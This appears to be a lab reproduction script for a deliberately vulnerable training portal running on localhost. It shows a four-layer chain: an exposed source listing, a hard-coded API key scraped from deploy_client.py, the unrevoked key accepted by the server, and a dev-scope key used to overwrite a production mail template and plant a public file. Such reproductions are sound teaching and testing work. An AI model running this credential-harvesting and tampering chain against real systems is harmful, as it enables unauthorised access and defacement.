#!/usr/bin/env bash
# main（脆弱な構成）で、4つの層の不備がつながって「外から見えたソースのキーで本番を編集できる」ことを再現する。
# すべて 127.0.0.1 の自分のラボだけに送る。第三者のシステムには絶対に実行しないこと。
set -euo pipefail

cd "$(dirname "$0")/.."
PORT="${LAB_PORT:-20680}"
SOURCE_PORT="${LAB_SOURCE_PORT:-20681}"
BASE_URL="http://127.0.0.1:${PORT}"
SOURCE_URL="http://127.0.0.1:${SOURCE_PORT}"

TMP_DIR="$(mktemp -d)"
trap 'rm -rf "$TMP_DIR"' EXIT
MARK="lab-tamper-$(date +%s)-$RANDOM"

echo "=== [0] Waiting for service readiness (${BASE_URL}/ready) ==="
ready_ok=0
for _ in $(seq 1 30); do
  if curl -fsS -m 2 "${BASE_URL}/ready" > "$TMP_DIR/ready.json" 2>/dev/null \
    && python3 - "$TMP_DIR/ready.json" <<'PY' 2>/dev/null
import json, sys
d = json.load(open(sys.argv[1], encoding="utf-8"))
sys.exit(0 if d.get("service") == "jusnity-ops-portal-lab" and d.get("templates_seeded") == 2 else 1)
PY
  then
    ready_ok=1
    break
  fi
  sleep 1
done
if [[ "$ready_ok" -ne 1 ]]; then
  echo "ERROR: jusnity-ops-portal-lab did not become ready on ${BASE_URL} (another service on this port?)" >&2
  exit 1
fi
python3 -c 'import json,sys; print("ready:", json.load(open(sys.argv[1]))["variant"])' "$TMP_DIR/ready.json"

echo "=== [1] Layer 1: the source storage is browsable from outside (${SOURCE_URL}) ==="
for p in "/" "/portal/" "/portal/deploy_client.py"; do
  code="$(curl -sS -m 5 -o "$TMP_DIR/src.out" -w '%{http_code}' "${SOURCE_URL}${p}" || true)"
  if [[ "$code" != "200" ]]; then
    echo "FAIL: expected 200 from source storage ${p}, got '${code}'" >&2
    exit 1
  fi
  cp "$TMP_DIR/src.out" "$TMP_DIR/src_$(echo "$p" | tr '/.' '__').out"
done
python3 - "$TMP_DIR/src__.out" "$TMP_DIR/src__portal_.out" <<'PY'
import pathlib, sys
root = pathlib.Path(sys.argv[1]).read_text(encoding="utf-8")
listing = pathlib.Path(sys.argv[2]).read_text(encoding="utf-8")
if "Index of /" not in root or "portal/" not in root:
    sys.exit("FAIL: directory listing of the source storage was not returned")
for f in ("deploy_client.py", "server.py", "keyadmin.py", "Dockerfile"):
    if f not in listing:
        sys.exit(f"FAIL: {f} not listed in /portal/")
print("REPRODUCED Layer 1: unauthenticated directory listing exposes portal/ (deploy_client.py, server.py, keyadmin.py, Dockerfile).")
PY

echo "=== [2] Layer 2: a credential is hard-coded in the exposed source ==="
LEAKED_KEY="$(python3 - "$TMP_DIR/src__portal_deploy_client_py.out" <<'PY'
import pathlib, re, sys
src = pathlib.Path(sys.argv[1]).read_text(encoding="utf-8")
m = re.search(r'^OPS_API_KEY\s*=\s*"([^"]+)"', src, re.M)
if not m:
    sys.exit("FAIL: no hard-coded OPS_API_KEY found in deploy_client.py")
print(m.group(1))
PY
)"
if [[ -z "$LEAKED_KEY" ]]; then
  echo "FAIL: could not extract the key" >&2
  exit 1
fi
echo "REPRODUCED Layer 2: OPS_API_KEY literal (${#LEAKED_KEY} chars) was read from the public source."

echo "=== [3] Layer 4: the leaked key has not been revoked ==="
code="$(curl -sS -m 5 -o "$TMP_DIR/whoami.json" -w '%{http_code}' -H "X-Ops-Key: ${LEAKED_KEY}" "${BASE_URL}/ops/whoami")"
python3 - "$code" "$TMP_DIR/whoami.json" <<'PY'
import json, sys
code, path = sys.argv[1], sys.argv[2]
if code != "200":
    sys.exit(f"FAIL: expected leaked key to be accepted (200), got {code}")
d = json.load(open(path, encoding="utf-8"))
if d != {"key_id": "vendor-dev-01", "scope": "dev"}:
    sys.exit(f"FAIL: unexpected whoami {d}")
print("REPRODUCED Layer 4: leaked key is still active (key_id=vendor-dev-01, scope=dev).")
PY

echo "=== [4] Layer 3: a dev-scope key can edit production (mail template + public file) ==="
code="$(curl -sS -m 5 -o "$TMP_DIR/orig.json" -w '%{http_code}' -H "X-Ops-Key: ${LEAKED_KEY}" "${BASE_URL}/ops/mail-templates/booking_confirm")"
if [[ "$code" != "200" ]]; then
  echo "FAIL: expected dev key to read the template (200), got ${code}" >&2
  exit 1
fi
python3 - "$MARK" > "$TMP_DIR/tamper.json" <<'PY'
import json, sys
print(json.dumps({"body": "{agency_name} ご担当者様\n\n【教材の改ざんマーカー " + sys.argv[1] + "】\n"}, ensure_ascii=False))
PY
code="$(curl -sS -m 5 -o "$TMP_DIR/put.json" -w '%{http_code}' -X PUT -H "X-Ops-Key: ${LEAKED_KEY}" \
  -H 'Content-Type: application/json' --data-binary @"$TMP_DIR/tamper.json" "${BASE_URL}/ops/mail-templates/booking_confirm")"
if [[ "$code" != "200" ]]; then
  echo "FAIL: expected template edit with dev key to succeed (200), got ${code}" >&2
  exit 1
fi
curl -fsS -m 5 "${BASE_URL}/notify/preview/booking_confirm" > "$TMP_DIR/preview.txt"
if ! grep -qF "$MARK" "$TMP_DIR/preview.txt"; then
  echo "FAIL: tamper marker not visible in the public mail preview" >&2
  exit 1
fi

PLANTED="lab_planted_${RANDOM}.txt"
code="$(curl -sS -m 5 -o "$TMP_DIR/putfile.json" -w '%{http_code}' -X PUT -H "X-Ops-Key: ${LEAKED_KEY}" \
  --data-binary "planted ${MARK}" "${BASE_URL}/ops/files/${PLANTED}")"
if [[ "$code" != "200" ]]; then
  echo "FAIL: expected file placement with dev key to succeed (200), got ${code}" >&2
  exit 1
fi
if ! curl -fsS -m 5 "${BASE_URL}/files/${PLANTED}" | grep -qF "$MARK"; then
  echo "FAIL: planted file is not served from /files/${PLANTED}" >&2
  exit 1
fi

# 後片付け：テンプレートを元の本文に戻す（公開ファイルは down -v で消える）
python3 - "$TMP_DIR/orig.json" > "$TMP_DIR/restore.json" <<'PY'
import json, sys
d = json.load(open(sys.argv[1], encoding="utf-8"))
print(json.dumps({"body": d["body"]}, ensure_ascii=False))
PY
curl -fsS -m 5 -o /dev/null -X PUT -H "X-Ops-Key: ${LEAKED_KEY}" -H 'Content-Type: application/json' \
  --data-binary @"$TMP_DIR/restore.json" "${BASE_URL}/ops/mail-templates/booking_confirm"
echo "REPRODUCED Layer 3: dev-scope key edited the production mail template and planted /files/${PLANTED}."

echo "ALL VULNERABILITY REPRODUCTION CHECKS PASSED"
